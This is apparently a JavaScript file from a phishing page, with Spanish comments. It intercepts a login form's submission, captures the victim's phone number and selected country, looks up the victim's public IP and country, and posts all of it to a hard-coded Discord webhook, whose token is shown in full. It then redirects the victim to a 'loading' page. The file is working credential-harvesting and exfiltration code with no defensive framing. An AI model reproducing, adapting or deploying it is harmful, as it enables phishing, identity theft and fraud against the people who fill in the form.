
document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault(); 

    const country = document.querySelector('select[name="country"]').value;
    const tlef = document.querySelector('input[name="tlef"]').value;

    // Webhook de Discord
    const discordWebhook = "https://discord.com/api/webhooks/1422640497578606704/L4Sy5jAH0euK7vhvX2qGYuyJokTMmozjM8Mc2htxMHU1gNDO0v3uZRMjt_BIS6ABJn8i";

    try {
        // Obtener IP pública
        const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        const userIp = ipData.ip;

        // Obtener país desde IP
        const countryResponse = await fetch(`https://ipapi.co/${userIp}/country_name`);
        const userCountry = await countryResponse.text();

        // Mensaje final
        const message = `🌍 País seleccionado: ${country}\n📞 Teléfono: ${tlef}\n🌐 IP: ${userIp}\n📍 País detectado: ${userCountry}`;

        // Enviar a Discord
        const response = await fetch(discordWebhook, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ content: message })
        });

        if (response.ok) {
            window.location.href = "loading.html";
        } else {
            alert("❌ Error al enviar la información a Discord.");
        }
    } catch (error) {
        console.error("Error:", error);
        alert("Ocurrió un error al intentar enviar la información.");
    }
});

